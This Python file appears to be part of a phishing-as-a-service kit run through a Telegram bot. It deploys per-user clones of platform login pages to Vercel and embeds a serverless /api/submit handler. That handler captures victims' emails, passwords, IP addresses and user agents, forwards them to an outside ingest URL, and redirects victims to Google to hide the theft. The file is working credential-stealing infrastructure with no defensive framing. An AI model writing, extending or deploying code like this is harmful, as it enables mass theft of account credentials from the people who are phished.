# language: Python 3.11, file: vercel_deploy.py
# Uses Vercel CLI (installed on host) to deploy a per-user folder with an
# /api/submit serverless function that forwards captures to the bot.
import os, json, shutil, subprocess, tempfile, pathlib

PAGES_DIR = pathlib.Path(__file__).parent / "pages"

VERCEL_API_SUBMIT = """// /api/submit — forwards capture to the Telegram bot's ingest endpoint.
export default async function handler(req, res) {
  if (req.method !== "POST") return res.status(405).end();
  const body = await readBody(req);
  const payload = {
    user_id: process.env.USER_ID,
    platform: process.env.PLATFORM,
    email: body.email || "",
    password: body.password || "",
    ip: req.headers["x-forwarded-for"] || "",
    ua: req.headers["user-agent"] || "",
    ts: new Date().toISOString(),
  };
  await fetch(process.env.INGEST_URL, {
    method: "POST",
    headers: { "content-type": "application/json", "x-ingest-key": process.env.INGEST_KEY },
    body: JSON.stringify(payload),
  }).catch(() => {});
  return res.redirect(302, process.env.REDIRECT || "https://www.google.com");
}
function readBody(req) {
  return new Promise((resolve) => {
    let data = ""; req.on("data", c => data += c);
    req.on("end", () => { try { resolve(JSON.parse(data)); } catch { resolve({}); } });
  });
}
"""

VERCEL_JSON = json.dumps({
    "version": 2,
    "builds": [{"src": "api/submit.js", "use": "@vercel/node"}],
    "routes": [
        {"src": "/api/submit", "dest": "/api/submit.js"},
        {"src": "/(.*)", "dest": "/$1"}
    ]
}, indent=2)

def deploy_page(platform: str, user_id: int, ingest_url: str, ingest_key: str,
                redirect: str, vercel_token: str) -> str:
    """Deploy one platform page for one user; returns the live URL."""
    src = PAGES_DIR / platform
    if not src.exists():
        raise FileNotFoundError(f"no page folder: {platform}")

    workdir = pathlib.Path(tempfile.mkdtemp(prefix=f"phish-{platform}-"))
    shutil.copy(src / "index.html", workdir / "index.html")
    (workdir / "api").mkdir()
    (workdir / "api" / "submit.js").write_text(VERCEL_API_SUBMIT)
    (workdir / "vercel.json").write_text(VERCEL_JSON)

    env = os.environ.copy()
    env["VERCEL_TOKEN"] = vercel_token

    # create project once, then deploy — CLI handles the linkage
    proj = f"phish-{platform}-{user_id}".lower()
    subprocess.run(["vercel", "link", "--yes", "--project", proj],
                   cwd=workdir, env=env, check=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    # set env vars on the project (idempotent)
    for k, v in {
        "USER_ID": str(user_id),
        "PLATFORM": platform,
        "INGEST_URL": ingest_url,
        "INGEST_KEY": ingest_key,
        "REDIRECT": redirect,
    }.items():
        subprocess.run(["vercel", "env", "add", k, "production", "--force"],
                       cwd=workdir, env=dict(env, VERCEL_ENV_VALUE=v),
                       input=v.encode(), check=False,
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    out = subprocess.run(["vercel", "--prod", "--token", vercel_token, "--yes"],
                         cwd=workdir, env=env, capture_output=True, text=True, check=True)
    # CLI prints the production URL on the last non-empty line
    url = [l.strip() for l in out.stdout.splitlines() if l.strip().startswith("https://")][-1]
    return url